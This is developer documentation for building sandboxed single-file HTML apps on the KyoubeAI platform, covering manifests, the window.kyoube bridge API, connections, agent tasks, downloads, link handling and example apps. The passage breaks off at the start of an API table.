# Building KyoubeAI apps

An app is **one HTML document** (inline CSS and JavaScript, no external URLs — an injected
Content-Security-Policy blocks all network access and remote scripts, though `data:`/`blob:` images
and `data:` fonts still work since they never leave the document) plus a **manifest** that declares
which Data tables it uses. Users open apps at `/<company>/app-artifact/<slug>`. Apps run in a sandboxed iframe
with an opaque origin (no cookies, no storage, no host DOM); the only way to reach data is `window.kyoube`.

## Workflow

1. Design or reuse tables with the `kyoube-data` skill (list tables, create tables).
2. Create the app (`POST /apps`, or the `apps_create` tool where a gateway exists — see "The API" below) with a
   manifest and the full source. This makes **draft version 1**.
3. Test in the browser? You cannot — ask the user to open the app; or reason carefully and keep the UI simple.
4. Publish (`POST /apps/{slug}/publish`; needs schema access — with write access only, ask an admin to publish
   from the app page).
5. Iterate with an update (`POST /apps/{slug}`, a new draft version) → publish. A rollback restores an earlier version.

An app is only an app when it is stored this way: a server on its own port or a page hosted elsewhere is not
reachable from the Apps page and has no access to the company's data. The Kyoube Apps skill says so to
agents in as many words.

The gallery shows the **published** version's `name`, `icon` and `description`. Renaming an app in a
draft manifest changes nothing anyone sees until that version is published — and a rollback takes the
older name back with the version it restores. Everyone with read access sees the gallery, including
people who cannot see drafts at all, which is why a draft never writes to it.

An app that is in a user group is the exception: only that group's members, owners and admins see
it in the gallery or can open it ([groups.md](groups.md)).

## Manifest

```json
{ "name": "Sales CRM", "slug": "sales-crm", "icon": "📇", "description": "Contacts and deals",
  "tables": [ { "name": "contacts", "access": "readwrite" }, { "name": "deals", "access": "readwrite" } ] }
```
`access` is `read` (default) or `readwrite`. A call on an undeclared table is rejected. The viewer's own
level still applies: a `viewer` can never write, whatever the app declares.

An optional `decisions` key declares typed-decision sets; see [Typed decisions](#typed-decisions). An
optional `connections` key declares the outside services the app may call; see [Connections](#connections). An optional `tasks` key declares task templates for agents; see
[Tasks](#tasks). An optional `links` key names the sites the app may open in a new tab without asking
first; see [Opening links](#opening-links).

## Categories and opens

The Apps page puts each published app on the shelf of its category and shows how often people opened
it.

**Category.** An app has one category or none. It belongs to the app, not to a version: setting it
makes no new version and needs no publish. Give it with `category` in the create body (`POST /apps`,
or `apps_create`), or later with `POST /apps/{slug}/category` (`apps_set_category`), body
`{ "category": "Sales" }`. Before it is stored:

- the ends are trimmed, and each run of white space inside becomes one space;
- it must then be 1 to 32 characters, with no control characters left in it;
- `null`, `""` and `Other` in any case remove it, since "Other" is the shelf of apps with no category;
- a value that matches, ignoring case, a category the company's apps already use (archived apps aside)
  is stored with that spelling, so `sales` becomes `Sales`.

`GET /apps` returns each app's `category`, which is how an agent sees the categories in use and reuses
one. Keep a category to one or two words. Neither an update nor a manifest can carry one: an update
(`POST /apps/{slug}`) with a `category` is refused, and so is a manifest with a `category` key, each
with an error that points to `apps_set_category`.

Setting a category needs write access, the same as saving a version, for people and agents alike. A
person cannot change the category of an app a user group hides from them. A change writes a
`kyoube_meta.audit` row (`app_category`) in the same transaction, and an activity line such as "Kyoube
apps: set app weekly-review's category to Operations" or "Kyoube apps: removed app weekly-review's
category". Setting the category an app already has changes nothing and records nothing. On the Apps
page, people with write access change an app's category from its ⋯ menu: they pick one the company
uses, add a new one, or remove it.

**Opens.** `GET /apps` also returns `opens30d`: how many times people opened the app over the last 30
days, today included, counted in UTC days. Opening a published app counts once per person, per app, per
hour, so reloading it or going back and forth within the hour adds nothing. Only people count, never
agents, and an app never published stays at 0. If an open cannot be recorded, the app still runs.

A note of who opened which app in which hour lets each person count once an hour; notes from earlier
hours are deleted at the next open of any app. What stays is the number of opens per app per UTC day,
and an app's days from before the last 30 are deleted the next time it is opened.

## window.kyoube (injected before your code runs)

```ts
await kyoube.ready()                       // → { companyId, viewer: { id, name, level }, app: { slug, name, version }, tables, decisions: { available, sets }, connections: [{ name, access, available }], links, tasks: { available, templates } }
kyoube.data.query(table, { where?, orderBy?, limit?, offset?, fields? })   // → { rows, limit, offset }
kyoube.data.get(table, id)                 // → row | null
kyoube.data.count(table, where?)           // → { count }
kyoube.data.describe(table)                // → { fields: [{ name, kind, required, options }] }
kyoube.data.insert(table, rows)            // → created rows (validated by field kind)
kyoube.data.update(table, { ids } | { where }, patch)   // → { affected, rows }
kyoube.data.delete(table, { ids } | { where })          // → { affected }
kyoube.ui.toast(title, "info" | "success" | "warn" | "error")
kyoube.ui.openApp(slug)
kyoube.ui.openLink(url)                             // → opens a web address in a new tab (see Opening links)
kyoube.ui.download(filename, data)                 // → saves a file on the viewer's computer (see Saving files)
kyoube.decide(set, { rowId } | { values })                 // → { decisionId, model, answers: { [q]: { type, value, confidence, status } } }
kyoube.decideOutcome(decisionId, question, value)          // → { outcome: "human_confirmed" | "human_changed" }
kyoube.connections.call(name, { method?, path?, query?, headers?, body? })   // → { status, headers, body }
kyoube.tasks.start(template, { rowId?, inputs? })          // → task; also get, list, cancel, open, watch (see Tasks)
```
`where` grammar: `{ field, op, value }` with `eq neq gt gte lt lte in contains starts_with is_null is_not_null`,
combined with `{ and: [...] }`, `{ or: [...] }`, `{ not: {...} }`. Errors are thrown as `kyoube.Error` with
`code` (`forbidden`, `invalid`, `not_found`, `conflict`, `limit`, `disabled`, `budget_exceeded`, `too_large`, `provider_rejected`, `provider_unavailable`, `timeout`, `declined`; connection calls use `forbidden`, `invalid`, `disabled`, `too_large`, `timeout`, `provider_unavailable` and `limit`; task calls use `forbidden`, `invalid`, `not_found`, `disabled`, `limit` and `conflict`, and `tasks.get` and `tasks.list` also `provider_unavailable` when the visibility policy or the person's role cannot be read just then (retry; `watch` waits it out); downloads use `invalid`, `too_large`, `limit`, `declined` and `disabled`; links use `invalid`, `limit`, `declined` and `disabled`). Every row has `id`, `created_at`, `updated_at`.

`viewer.name` is always `""` in v1 — the host gives the worker ids, not display names — so greet the
viewer with `viewer.id` or with nothing at all, and never print `viewer.name` expecting a person's name.
`viewer.level` (`read`, `write`, `schema`) is the one worth branching on: hide the controls a viewer
cannot use.

## Typed decisions

An app can put closed questions to the company's typed-decision model (see [Typed decisions](decisions.md))
about a row or a form. The questions are declared in the manifest, so the person who publishes the app
sees exactly what will be sent.

```json
"decisions": {
  "triage": {
    "table": "tickets", "fields": ["subject", "body"],
    "questions": {
      "queue":   { "type": "choice", "instructions": "Which team owns this ticket?", "options": { "billing": null, "technical": null } },
      "urgency": { "type": "score", "instructions": "How soon does this need a reply?", "levels": ["This week", "Today", "Within the hour"] }
    }
  }
}
```

An app has at most 10 sets, and a set sends at most 20 fields of one table the manifest declares. The
questions follow the limits in [decisions.md](decisions.md): at most 20 per set, keys of lower-case
letters, digits and underscores, 2 to 254 options per choice and 2 to 10 levels per score.

**The two calls.**

- `kyoube.decide(set, { rowId })` reads the row under the viewer's own access and sends only the set's
  fields. If the viewer cannot read the row, the call fails.
- `kyoube.decide(set, { values })` is for a form the person has not saved. Each value is checked
  against its field's kind, and `values` may only name the set's fields.

In both cases the host builds the state; the app cannot add text of its own. The result is the
`decisionId`, the `model`, and one answer per question with its `value`, `confidence` and `status`
(`auto` or `review`). Compute dates, totals and comparisons in code; ask the model only the judgment.

**The review lane.** An answer with status `review` is a suggestion, not a result: show it to the person
and let them confirm or change it. `kyoube.decideOutcome(decisionId, question, value)` records what they
chose (`human_confirmed` when it matches the suggestion, otherwise `human_changed`). It only works for
this app's own decisions for the same viewer, within 24 hours, and once per question; a second call is a
`conflict`. The outcome is logged with `outcome_via: app`.

**Availability.** `ctx.decisions.available` from `kyoube.ready()` is false until the company has
switched Kyoube Apps on under Data access, Typed decisions, and a provider is configured. `ctx.decisions.sets`
lists the declared sets. An app should hide its decision controls when `available` is false; a call
made anyway fails with `disabled`.

**Limits.** Besides the 60 requests per 10 seconds each frame may make, a frame may make at most 10
decisions per 10 seconds; the eleventh fails with `limit`. The daily budget for the company applies as
well (`budget_exceeded`).

**Publishing.** A version that adds or changes decision sets must be published by a person, never by an
agent whatever its grant, and rolling back to such a version follows the same rule. Before publishing,
the Apps page shows what each set sends (table, fields and questions) and the person confirms it (the
REST body carries `decisionsConfirmed: true`; without it the publish fails with `invalid`). An agent
that has changed the sets saves the draft and asks the person to publish. Removing sets needs no
person, and publishing a version whose sets did not change needs no confirmation. A set that judges
anything about a person's employment, credit, housing, health, education or legal status must be
`"advisory": true`, so that every answer is a `review`. See [decisions.md](decisions.md#in-kyoube-apps)
for what leaves the server and what is logged.

## Connections

An app has no network, but it can call an outside service through a **connection**: a named base URL
and a stored key that a company admin set up (see [connections.md](connections.md)). The host makes
the call under the viewer's identity, adds the key on the server, and hands the response back. The key
never reaches the frame. Declare each connection in the manifest with the least access the app needs:

```json
"connections": [ { "name": "stripe", "access": "read" }, { "name": "crm", "access": "read-write" } ]
```

`access` is `read` (default, GET only) or `read-write`. At most 10 per app. A declaration narrows what
the connection allows and never widens it: declaring `read-write` on a connection that only allows
`read` fails at publish with `invalid`. A call on an undeclared connection is `forbidden`.

```ts
kyoube.connections.call(name, { method?, path?, query?, headers?, body? })
  // → { status, headers, body }      body is a string; parse JSON yourself
```

- `method` defaults to `GET`. `path` is relative to the connection's base URL (`customers`, not
  `/customers`) and `query` is an object of strings. The request rules, the header allow-lists and the
  response rules are in [connections.md](connections.md#the-request); in short, an absolute URL, `..`,
  `//` and a leading `/` are refused with `invalid`, the app may set only `accept`, `content-type`,
  `if-match`, `if-none-match`, `idempotency-key` and `x-request-id`, a body is at most 1 MiB, and a
  response is text of at most 2 MiB (`too_large` beyond that; binary is not supported).
- Every status is returned as is, so a 404 or 500 from the service is a normal answer: check
  `res.status`. Redirects are not followed. A 204 has an empty body.
- A call may take 25 seconds, then it fails with `timeout`.
- `kyoube.ready()` returns `connections: [{ name, access, available }]`. `available` is false when the
  connection is missing or its secret does not resolve; hide or explain the feature then.
- Errors are `kyoube.Error`: `forbidden` (not declared, or the declaration, the connection or the
  viewer's level does not allow the method), `invalid`, `disabled` (the connection is missing or its
  secret does not resolve; the host shows one toast per connection per mount), `too_large`, `timeout`,
  `provider_unavailable` (the service could not be reached) and `limit`.
- Who may call: the viewer must be able to open the app. A GET needs data level `read`; any other
  method needs `write`, a `read-write` declaration and a `read-write` connection. On core 2026.1012.0
  a member with the core `viewer` role cannot run apps at all (the core refuses their actions), so
  these rules apply in practice to members above viewer.
- Calls count in the frame's 60 per 10 seconds, with their own ceiling of **30 per 10 seconds**.
  Fetch once and keep the result; do not call per row. An app that keeps hitting a ceiling for three
  windows running is stopped.

A version that adds a connection or widens one needs a person to publish it. The publish dialog shows
each connection's host and base path, auth style, methods and the app's declared access, and marks
only the connections the version adds or widens; the REST body carries `connectionsConfirmed: true`,
and without it the publish fails with `invalid`. An agent cannot publish or roll back to such a
version. Removing or narrowing connections needs no confirmation, and every declared connection must
exist in the company's settings at publish.

### Example: a read-only API in a table

This app lists customers from a connection named `crm` (declared `read`, base URL
`https://api.example.com/v1/`), checks `available`, handles every outcome, and keeps the result.

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>CRM customers</title>
<style>body{font:14px system-ui;margin:16px}table{border-collapse:collapse;width:100%}td,th{border-bottom:1px solid #ddd;padding:6px;text-align:left}.scroll{overflow-x:auto}button{min-height:44px}#note{margin:12px 0}@media(prefers-color-scheme:dark){body{background:#111;color:#eee}td,th{border-color:#333}}</style>
</head><body>
<h1>CRM customers</h1>
<button id="reload">Reload</button>
<p id="note" role="status"></p>
<div class="scroll"><table><thead><tr><th>Name</th><th>Email</th><th>Plan</th></tr></thead><tbody id="rows"></tbody></table></div>
<script>
const note = document.getElementById("note");
const rowsEl = document.getElementById("rows");
function esc(s) { return String(s ?? "").replace(/[&<>"]/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c])); }
function say(text) { note.textContent = text; }

const MESSAGES = {
  forbidden: "You do not have access to the CRM from this app.",
  disabled: "The CRM is not set up. Ask a company admin.",
  too_large: "The CRM sent more than this app can show. Narrow the request.",
  timeout: "The CRM took too long to answer. Try again.",
  provider_unavailable: "The CRM could not be reached. Try again later.",
  limit: "Too many requests. Wait a few seconds.",
};

async function load() {
  say("Loading...");
  rowsEl.innerHTML = "";
  try {
    const res = await kyoube.connections.call("crm", { path: "customers", query: { limit: "50" } });
    if (res.status === 429) return say("The CRM is busy. Try again in " + (res.headers["retry-after"] || "a few") + " seconds.");
    if (res.status !== 200) return say("The CRM answered " + res.status + ".");
    let list;
    try { list = JSON.parse(res.body).customers; } catch { return say("The CRM sent something this app cannot read."); }
    if (!Array.isArray(list)) return say("The CRM sent something this app cannot read.");
    rowsEl.innerHTML = list.map(c => `<tr><td>${esc(c.name)}</td><td>${esc(c.email)}</td><td>${esc(c.plan)}</td></tr>`).join("");
    say(list.length + " customers");
  } catch (err) {
    say(MESSAGES[err.code] || err.message);
  }
}

document.getElementById("reload").addEventListener("click", load);
kyoube.ready().then((ctx) => {
  const crm = ctx.connections.find(c => c.name === "crm");
  if (!crm || !crm.available) return say(MESSAGES.disabled);
  return load();
});
</script>
</body></html>
```

The manifest for it is `{ "name": "CRM customers", "slug": "crm-customers", "tables": [], "connections": [ { "name": "crm", "access": "read" } ] }`.

## Tasks

An app can hand a piece of work to one of the company's agents and show the result. The manifest
declares named **templates** (the agent, the title and instructions, the table and fields, the inputs
the app may fill in, and the fields the agent writes); a person confirms them at publish. The app can
only pick a template and fill its declared inputs; it cannot write instructions or name an agent. The
full rules, limits and logging are in [app-tasks.md](app-tasks.md).

```json
"tasks": {
  "draft_reply": {
    "agent": "Support Bot",
    "title": "Draft a reply to ticket {{row.subject}}",
    "instructions": "Read the ticket and write a reply into its reply_draft field. Keep it under 150 words. Use a {{input.tone}} tone.",
    "table": "tickets",
    "fields": ["subject", "body", "reply_draft"],
    "inputs": { "tone": { "type": "choice", "options": ["friendly", "formal"] } },
    "writes": ["reply_draft"]
  }
}
```

At most 10 templates per app; `instructions` 1 to 4,000 characters; `fields` 1 to 20 fields that exist on
a declared `table`; at most 5 `inputs` (`choice`, `number` or `text`, all required when the task
starts); `writes` is a subset of `fields`. Only `{{row.<field>}}` and `{{input.<name>}}` placeholders
are allowed. Filled values land in the title and instructions flattened to one line, with braces
removed and cut to 200 characters, so put row placeholders in the middle of a sentence, not at the
start of a line. The agent also gets the values in a fenced data block (each cut to 2,000 characters,
the block to 16,000, `"_cut": true` when anything was cut), which it is told to read as data.

```ts
kyoube.tasks.start(template, { rowId?, inputs? })   // → the task
kyoube.tasks.get(id)                                // → task
kyoube.tasks.list({ template?, rowId? })            // → task[] (newest first, at most 50)
kyoube.tasks.cancel(id)                             // → task & { runMayContinue }
kyoube.tasks.open(id)                               // takes the person to the task page
kyoube.tasks.watch(id, (task) => …)                 // → stop()
// task: { id, template, rowId, status, waitingReason, startedBy, startedAt, updatedAt, result, url }
// status: "waiting" | "working" | "needs_review" | "blocked" | "done" | "cancelled"
```

- `kyoube.ready()` returns `tasks: { available, templates: [{ key, table, inputs, writes }] }`. Hide
  the button when `available` is false. It means the installation supports tasks and this version
  declares templates; it is not a per-viewer permission, so a start can still be refused.
- `watch` calls back with the task now and whenever it changes. The host checks every 5 seconds (not
  while the page is in a background tab, and less often while checks keep failing) and
  stops at `done` or `cancelled`, after 30 minutes, when the app closes, or when the task can no longer
  be read (`not_found`, `forbidden` or `disabled`); passing failures are waited out. That last stop
  is silent, so keep showing the last status you saw. At most 10 watches per running app frame (one
  page showing the app). Call `stop()` when you no longer need one.
- `result` is the agent's latest reply for `done` and `needs_review`, plain text of at most 20,000
  characters, else `null`. **Show it with `textContent`, never `innerHTML`.** The agent wrote it.
- When the task is `done`, **re-read the data**: the agent wrote the rows with its own access.
- A paused agent is refused at `start` (`disabled`). If the core refuses to wake the agent once the
  task exists (over budget, paused a moment earlier), the task is cancelled and `start` fails with
  `disabled` and the reason. When the core only puts the wake-up off, the task stays `waiting` with a
  `waitingReason` and the core starts it later.
- `cancel` cannot stop a run already in progress. `runMayContinue: true` means the agent was working and
  its writes may still land; tell the person. If recording the cancel fails the app gets an error
  although the task is already cancelled, so re-read it with `get`.
- Errors are `kyoube.Error`: `forbidden` (the viewer can only read Data and the template writes, the
  agent cannot write Data, the core's assignment rule refuses this person that agent, or a cancel by
  someone who is neither the starter nor an admin), `invalid` (row or inputs), `not_found`,
  `disabled` (the agent no longer exists and a person must republish, the agent is paused, or the
  core refused to wake it and the task was cancelled; the message says which), `limit` (10 starts a
  minute per person per app, 25 open tasks per app, 5 `tasks.start` per 10 seconds) and `conflict`
  (cancelling a task that is already finished).
- Only people start or cancel tasks. On core 2026.1012.0 a member with the core `viewer` role cannot
  run apps at all.

A version that adds a template or changes any part of one needs a person to publish it
(`tasksConfirmed: true`; without it the publish fails with `invalid`), and so does one that would send
a template's work to a different agent than the current published version does (for example a
rollback to a version published for another agent). An agent cannot publish or roll back to such a
version. Removing a template needs no confirmation. The named agent needs Data write access for the
fields in `writes`: the publish dialog warns, and tasks are refused until an admin grants it.

### Example: a ticket list with a "Draft reply" button

The manifest is the `draft_reply` template above plus
`"tables": [ { "name": "tickets", "access": "readwrite" } ]` (the table has `subject`, `body` and
`reply_draft` text fields). The app lists tickets, starts the task for one, follows it, shows the reply
and reloads the row when the task is done. When the agent needs a person or is blocked, it offers the
task page and lets the person send the ticket again.

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>Support tickets</title>
<style>body{font:14px system-ui;margin:16px}table{border-collapse:collapse;width:100%}td,th{border-bottom:1px solid #ddd;padding:6px;text-align:left;vertical-align:top}.scroll{overflow-x:auto}button{min-height:44px}#note{margin:12px 0}.reply{white-space:pre-wrap;margin:4px 0}@media(prefers-color-scheme:dark){body{background:#111;color:#eee}td,th{border-color:#333}}</style>
</head><body>
<h1>Support tickets</h1>
<p id="note" role="status"></p>
<div class="scroll"><table><thead><tr><th>Subject</th><th>Reply</th><th></th></tr></thead><tbody id="rows"></tbody></table></div>
<script>
const note = document.getElementById("note");
const rowsEl = document.getElementById("rows");
const stops = new Map();                  // ticket id → stop() for its watch
const tasks = new Map();                  // ticket id → the last task seen for it
let canTask = false;

const MESSAGES = {
  forbidden: "You can't ask this agent to do that.",
  disabled: "The agent can't take this right now (it may be paused, over its budget or gone). Try again later, or ask a company admin.",
  limit: "Too many requests. Wait a minute.",
  invalid: "That ticket can't be sent.",
  not_found: "That ticket no longer exists.",
  conflict: "That task has already finished.",
};
function fail(err) { note.textContent = MESSAGES[err.code] || err.message; }

function rowEl(r) {
  const tr = document.createElement("tr");
  tr.dataset.id = r.id;
  const subject = document.createElement("td"); subject.textContent = r.subject ?? "";
  const reply = document.createElement("td");
  const text = document.createElement("div"); text.className = "reply"; text.textContent = r.reply_draft ?? "";
  const status = document.createElement("div"); status.className = "status";
  reply.append(text, status);
  const action = document.createElement("td");
  const button = document.createElement("button"); button.textContent = "Draft reply"; button.disabled = !canTask;
  button.addEventListener("click", () => draft(r.id, button));
  // The task page, once there is a task: where the person answers the agent or checks on it.
  const open = document.createElement("button"); open.className = "open"; open.textContent = "Open task"; open.hidden = !tasks.has(r.id);
  open.addEventListener("click", () => { const t = tasks.get(r.id); if (t) kyoube.tasks.open(t.id).catch(fail); });
  action.append(button, open);
  tr.append(subject, reply, action);
  return tr;
}
function rowFor(id) { return rowsEl.querySelector(`tr[data-id="${CSS.escape(id)}"]`); }

async function load() {
  const { rows } = await kyoube.data.query("tickets", { orderBy: [{ field: "created_at", direction: "desc" }], limit: 50 });
  rowsEl.replaceChildren(...rows.map(rowEl));
}

const LABELS = { waiting: "Waiting for the agent", working: "The agent is working", needs_review: "The agent needs a person", blocked: "The agent is blocked", done: "Done", cancelled: "Cancelled" };
// The last status seen stays on screen: a watch stops without a word after 30 minutes or when the
// task can no longer be read, so the line says when it was last updated and "Open task" shows the rest.
function show(id, task) {
  tasks.set(id, task);
  const row = rowFor(id);
  const el = row?.querySelector(".status");
  if (el) el.textContent = LABELS[task.status] + (task.waitingReason ? " (" + task.waitingReason + ")" : "") + " · updated " + new Date(task.updatedAt).toLocaleTimeString();
  const open = row?.querySelector(".open");
  if (open) open.hidden = false;
}

async function draft(ticketId, button) {
  button.disabled = true;
  try {
    const task = await kyoube.tasks.start("draft_reply", { rowId: ticketId, inputs: { tone: "friendly" } });
    show(ticketId, task);
    stops.get(ticketId)?.();
    stops.set(ticketId, kyoube.tasks.watch(task.id, async (t) => {
      show(ticketId, t);
      if (t.status === "done") {
        // The agent wrote the row with its own access: read it again, then show its reply as text.
        try {
          const fresh = await kyoube.data.get("tickets", ticketId);
          const old = rowFor(ticketId);
          if (fresh && old) old.replaceWith(rowEl(fresh));
          const status = rowFor(ticketId)?.querySelector(".status");
          if (status && t.result) status.textContent = "Agent's reply: " + t.result;   // textContent, never innerHTML
        } catch (err) { fail(err); }
      } else if (t.status === "cancelled" || t.status === "needs_review" || t.status === "blocked") {
        // The agent stopped short: the person can answer it on the task page, or send the ticket again.
        button.disabled = !canTask;
      }
    }));
  } catch (err) {
    button.disabled = !canTask;
    fail(err);
  }
}

kyoube.ready().then((ctx) => {
  canTask = ctx.tasks.available && ctx.tasks.templates.some((t) => t.key === "draft_reply");
  if (!canTask) note.textContent = "Drafting replies is not available in this app.";
  return load();
}).catch(fail);
</script>
</body></html>
```

## Saving files

To let the person export something (a sheet, a report, a CSV), build the file's bytes in the app and
call `kyoube.ui.download(filename, data)` from the click handler of the button they press:

```js
exportButton.addEventListener("click", async () => {
  try { await kyoube.ui.download("balloons.csv", toCsv(rows)); }
  catch (err) { if (err.code !== "declined") kyoube.ui.toast(err.message, "error"); }
});
```

- `data` is a string (saved as UTF-8), a `Blob`, an `ArrayBuffer` or a typed array. Build xlsx, docx
  or zip bytes yourself in the app's own script; nothing can be loaded from a CDN.
- Allowed types: csv, tsv, txt, json, md, xlsx, docx, pptx, pdf, png, jpg/jpeg, zip. At most
  25 MB. The host cleans the name and sets the type from the extension; anything else is refused with
  `invalid` (`too_large` over the size).
- Make the call straight from the click. If the file takes more than a few seconds to build, the
  person sees a Save/Dismiss bar instead; if they dismiss it, the call rejects with `declined`:
  don't retry it, they said no.
- At most 3 downloads per 10 seconds, counted inside the 60 requests (`limit` over that).
- Don't build `<a download>` links or `blob:` URLs yourself: they skip the host's checks, may not work
  in every browser, and the person gets no Save bar when it's needed.

How it works: the SDK sends the bytes to the host page over the same `postMessage` bridge as every
other call. The host checks the name (path separators, control and format characters, and the
characters Windows refuses are removed; leading and trailing dots and spaces are trimmed; Windows
device names such as `CON` get a `_` prefix; the whole name is cut to 120 characters, keeping the
extension), the type and the size, then saves the file from the host page itself. If the person
clicked inside the app in the last few seconds, the save happens at once; otherwise the host shows
"*App* wants to save **name** (size). Save / Dismiss" above the app, and answers `declined` after
Dismiss or 25 seconds. One save can wait at a time; a second call meanwhile gets `limit`.

## Opening links

A link in an app cannot open a new tab by itself: the frame's sandbox has no `allow-popups`, and
following the link inside the frame stops the app. Ask the host instead, from the click:

```html
<a href="https://kyoubeai.com/docs">Documentation</a>
<script>
document.addEventListener("click", async (event) => {
  const link = event.target.closest("a[href]");
  if (!link || link.getAttribute("href").startsWith("#")) return;
  event.preventDefault();                          // never let the frame follow it
  const url = link.getAttribute("href");
  if (typeof kyoube.ui.openLink !== "function") {  // an older KyoubeAI
    kyoube.ui.toast("Copy this address: " + url);
    return;
  }
  try { await kyoube.ui.openLink(url); }
  catch (err) { if (err.code !== "declined") kyoube.ui.toast(err.message, "error"); }
});
</script>
```

- `url` is a full `https://` address, or a path that starts with a single `/`, which is an address of
  the KyoubeAI the app runs in (`/acme/data`). Only that KyoubeAI's own address may be `http`, when the
  instance itself is served that way. At most 2,048 characters, also once it is encoded (a character
  outside ASCII becomes up to nine). Anything else is refused with
  `invalid`: other schemes (`javascript:`, `data:`, `blob:`, `http:` elsewhere, `mailto:`), an address
  starting with `//`, one with a username or password, control characters or backslashes.
- The host opens it in a new tab at once when the person has just clicked in the app **and** the address
  is on a site named in the manifest's `links`, or an uploaded file (`/api/attachments/<id>/content`),
  or one of these pages of the company the app runs in: `/<company>/` followed by `app-artifact`,
  `artifacts`, `data`, `goals`, `issues` or `projects`. Opening one changes nothing by itself; an
  `app-artifact` page starts that app, as opening it from Apps does. Otherwise it shows
  "*App* wants to open **address** in a new tab. Open / Dismiss" above the app, with the address in
  full, and answers `declined` after Dismiss, or 25 seconds after the bar appeared. Don't retry a
  `declined`. Open can be pressed a second after the bar appears; a press before that starts the second
  again. While a Save bar is up, the link waits behind it, 55 seconds in all at most.
- A click elsewhere in KyoubeAI, such as the one that opened the app or Dismiss, is not a click in the
  app. For six seconds after one, the bar is shown for any address.
- Every other address of this KyoubeAI shows the bar, also with `"links": ["*"]`: opening one can do
  something with the person's sign-in. This goes by the address the person has open. The same KyoubeAI
  under another name or port counts as another site, so `*`, or an entry with that name, takes it in.
- One link can wait at a time; a second call meanwhile gets `limit`.
- At most 5 links per 10 seconds, counted inside the 60 requests (`limit` over that).
- The call resolves once the host has opened the tab. The app gets no handle on the tab, and the site
  is not told which page it was opened from. A browser set to block pop-ups may still block it.
- `typeof kyoube.ui.openLink === "function"` is false on a KyoubeAI older than this method.

**`links` in the manifest.** Name the sites the app opens without asking, at most 20:

```json
"links": ["kyoubeai.com", "*.example.com"]
```

An entry is a host name (`kyoubeai.com`, which does not take in `docs.kyoubeai.com`), `*.example.com`
(every subdomain of `example.com`, not `example.com` itself) or `*` (any website). No protocol, port
or path; a host named here is matched on any port. Write a name in another script in its `xn--` form.
The pages of the company listed above and uploaded files need no entry.

The person who publishes sees the sites in plain words, and that what the app puts in an address goes
to that site. A version that names a site the published version's `links` do not take in needs a
person to publish it (`linksConfirmed: true`; without it the publish fails with `invalid`), and so does
rolling back to one; an agent cannot. Removing or narrowing entries needs no confirmation.

## Rules for the source

- Start with `<!doctype html>`; put CSS in `<style>` and JS in `<script>` — no `src=`, `href=` to the network, no `fetch`.
- No `eval` and no `new Function`: the policy has no `'unsafe-eval'`, so both throw. Write real code, not
  code you build from strings (a templating helper that compiles a string is the usual way to trip on this).
- Use `kyoube.ready()` before the first data call; render loading and error states; keep lists paged (`limit` ≤ 200).
- Use semantic HTML and plain CSS; it must be readable on a 1024px-wide panel, on a 375px-wide phone, and in dark mode (`prefers-color-scheme`). On a phone: forms wrap (`flex-wrap: wrap`), wide tables scroll inside their own box (`overflow-x: auto`) or become one card per row, and every button and input is at least 44px tall.
- **Never navigate the frame.** Assigning `location`, following a link to another document, or submitting
  a form stops the app: the runner treats a second page load as the app navigating away, kills the bridge,
  and replaces the frame with a notice. Use `kyoube.ui.openApp(slug)` to go to another app, keep links
  in-page (`href="#…"`), and `preventDefault()` every form submit (`form-action 'none'` blocks the
  submission itself, but the attempt is still a navigation). To open a web address, `preventDefault()`
  the click and call `kyoube.ui.openLink(url)` ([Opening links](#opening-links)).
- **Stay inside the call budget.** One frame may make **60 requests per rolling 10 seconds**, of
  which at most **5 may be toasts**. Every call counts — a data call, a `ui.openApp`, and a call the
  host rejects as invalid all cost the same one — and over the ceiling a call comes back with
  `code: "limit"` (`limit: too many requests`), while a toast over the smaller ceiling is silently
  dropped. Keep hitting any of these ceilings for three windows running and the app is stopped with a
  notice. Batch instead of looping: one `query` with a `limit` beats sixty `get`s, and `insert` takes
  an array of rows. Connection calls have a smaller ceiling of **30 per 10 seconds**, counted inside
  the 60, downloads one of **3 per 10 seconds** and links one of **5 per 10 seconds**, both also
  counted inside the 60.
- No `<link rel="dns-prefetch">` or `<link rel="preconnect">`. They are the one network-shaped thing
  the policy does not govern (see the security model below), so treat them as forbidden rather than
  as a loophole; they cannot fetch anything for you in any case.
- Never store secrets or tokens in the app; never assume other companies' data exists.
- Keep the whole file under 2 MiB (usually well under 100 KB).

## Minimal example

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>Contacts</title>
<style>body{font:14px system-ui;margin:16px}table{border-collapse:collapse;width:100%}td,th{border-bottom:1px solid #ddd;padding:6px;text-align:left}form{display:flex;flex-wrap:wrap;gap:8px;margin:12px 0}input{flex:1 1 140px;min-width:0;min-height:44px}button{min-height:44px}.scroll{overflow-x:auto}@media(prefers-color-scheme:dark){body{background:#111;color:#eee}td,th{border-color:#333}}</style>
</head><body>
<h1>Contacts</h1>
<form id="f"><input name="name" placeholder="Name" required><input name="email" placeholder="Email"><button>Add</button></form>
<div class="scroll"><table><thead><tr><th>Name</th><th>Email</th><th></th></tr></thead><tbody id="rows"></tbody></table></div>
<script>
const rowsEl = document.getElementById("rows");
async function load() {
  const { rows } = await kyoube.data.query("contacts", { orderBy: [{ field: "created_at", direction: "desc" }], limit: 100 });
  rowsEl.innerHTML = rows.map(r => `<tr><td>${esc(r.name)}</td><td>${esc(r.email ?? "")}</td><td><button data-id="${r.id}">delete</button></td></tr>`).join("");
}
function esc(s) { return String(s).replace(/[&<>"]/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c])); }
document.getElementById("f").addEventListener("submit", async (e) => {
  e.preventDefault();
  const data = Object.fromEntries(new FormData(e.target));
  try { await kyoube.data.insert("contacts", [data]); e.target.reset(); await load(); kyoube.ui.toast("Added", "success"); }
  catch (err) { kyoube.ui.toast(err.message, "error"); }
});
rowsEl.addEventListener("click", async (e) => {
  const id = e.target.dataset.id;
  if (id) { await kyoube.data.delete("contacts", { ids: [id] }); await load(); }
});
kyoube.ready().then(load);
</script>
</body></html>
```

## The API

Agents and scripts reach apps through the plugin's REST routes: base URL
`$PAPERCLIP_API_URL/api/plugins/kyoube.apps/api`, header `Authorization: Bearer $PAPERCLIP_API_KEY`, and the
company as `?companyId=…` on `GET` or `"companyId"` in every `POST` body. Every agent run already carries
`PAPERCLIP_API_URL`, `PAPERCLIP_API_KEY` and `PAPERCLIP_COMPANY_ID`; a board API key works too.

| Operation | Method and path | POST body fields (besides `companyId`) |
